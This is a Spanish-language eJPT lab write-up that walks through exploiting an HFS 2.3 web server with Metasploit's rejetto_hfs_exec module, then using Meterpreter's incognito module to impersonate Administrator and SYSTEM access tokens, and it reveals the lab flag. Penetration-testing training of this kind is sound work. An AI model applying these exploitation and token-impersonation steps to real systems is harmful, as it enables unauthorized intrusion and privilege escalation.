---
title: "Access Token"
aliases:
  - "Access Token Impersonation"
  - "eJPT - Access Token"
course: eJPT
module: "2. Host & Network Penetration Testing"
type: lab
tags:
  - ine/ejpt/windows
  - tipo/lab
lang: es
---

# 🔬 Access Token

[eJPT - PTSv2](../../../README.md) / [2. Host & Network Penetration Testing](../../README.md) / [Ataques a Sistemas/Hosts](../../1-system-attack.md) / [Ataques a Windows](../windows-attacks.md) / **Access Token**

## Laboratorio 1

> [!example] 🔬 [Privilege Escalation: Impersonate](https://attackdefense.com/challengedetails?cid=2353)
> - IP objetivo: `10.4.22.75`
> - **Suplantación de Access Token** (*Access Token impersonation*)

### Enumeración

```bash
nmap 10.4.22.75
```

```bash
PORT      STATE SERVICE
80/tcp   open  http
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3389/tcp open  ms-wbt-server
```

- Determinar la información de versión del servidor web en el puerto `80`

```bash
nmap -sV -p 80 10.4.22.75
```

```bash
80/tcp open  http    HttpFileServer httpd 2.3
```

- Sin usar `nmap`, la versión del servidor `http` puede comprobarse en un navegador abriendo el enlace:
  - `http://10.4.22.75/`

### Explotación

```bash
searchsploit hfs
msfconsole -q
```

- Establecer la IP objetivo como **variable GLOBAL RHOSTS**

```bash
setg RHOSTS 10.4.22.75
```

```bash
search rejetto
use exploit/windows/http/rejetto_hfs_exec
options
exploit
```

```bash
sysinfo
    Computer        : ATTACKDEFENSE
    OS              : Windows 2016+ (10.0 Build 17763).
    Architecture    : x64
    System Language : en_US
    Meterpreter     : x86/windows
```

- Migrar la sesión actual de `meterpreter` x86 a un proceso x64

```bash
pgrep explorer
migrate 3640
    [*] Migrating from 1692 to 3640...
    [-] core_migrate: Operation failed: Access is denied.

getuid
	Server username: NT AUTHORITY\LOCAL SERVICE
# LOCAL SERVICE account is by default unprivileged

getprivs
    SeAssignPrimaryTokenPrivilege
    SeAuditPrivilege
    SeChangeNotifyPrivilege
    SeCreateGlobalPrivilege
    SeImpersonatePrivilege
    SeIncreaseQuotaPrivilege
    SeIncreaseWorkingSetPrivilege
    SeSystemtimePrivilege
    SeTimeZonePrivilege
```

- Esta sesión de `meterpreter` (con esta cuenta de usuario específica) puede utilizarse para suplantar otros *access tokens* disponibles.

### Escalada de Privilegios (Privilege Escalation)

#### Suplantación de Access Token (Access Token Impersonation)

```bash
load incognito
# if the session dies, run the exploit again
```

```bash
list_tokens -u

    Delegation Tokens Available # Interactive Logon
    ========================================
    ATTACKDEFENSE\Administrator
    NT AUTHORITY\LOCAL SERVICE

    Impersonation Tokens Available # Non-Interactive Logon
    ========================================
    No tokens available
```

![Módulo incognito de Meterpreter](assets/image-20230317130902280.png)

- El *access token* de la cuenta `ATTACKDEFENSE\Administrator` proporcionaría privilegios elevados

```bash
impersonate_token "ATTACKDEFENSE\Administrator"

getuid
	Server username: ATTACKDEFENSE\Administrator
getprivs
	[-] stdapi_sys_config_getprivs: Operation failed: Access is denied.
pgrep explorer
migrate 3640

getprivs
```

![Suplantación de Access Token](assets/image-20230317131313929.png)

- Al listar los tokens con esta cuenta, pueden aparecer tokens adicionales disponibles

```bash
list_tokens -u

    Delegation Tokens Available
    ========================================
    ATTACKDEFENSE\Administrator
    NT AUTHORITY\LOCAL SERVICE
    NT AUTHORITY\SYSTEM
    Window Manager\DWM-1

    Impersonation Tokens Available
    ========================================
    Font Driver Host\UMFD-0
    Font Driver Host\UMFD-1
    NT AUTHORITY\NETWORK SERVICE
```

- Se puede suplantar a `NT AUTHORITY\SYSTEM`, obteniendo los privilegios asociados a su *access token*

```bash
impersonate_token "NT AUTHORITY\SYSTEM"
```

- En caso de no encontrar tokens de tipo *Delegation* o *Impersonation*, puede utilizarse el **`Potato Attack`** para obtener o generar un *access token* de `NT AUTHORITY/SYSTEM`, suplantarlo y obtener los privilegios asociados.
- Obtener la *flag* del laboratorio:

```
cd C:\\Users\\Administrator\\Desktop\\
```

> [!success]- Revelar Flag 🚩
> `x28c832a39730b7d46d6c38f1ea18e12`
>
> ![](assets/image-20230317132422697.png)

------
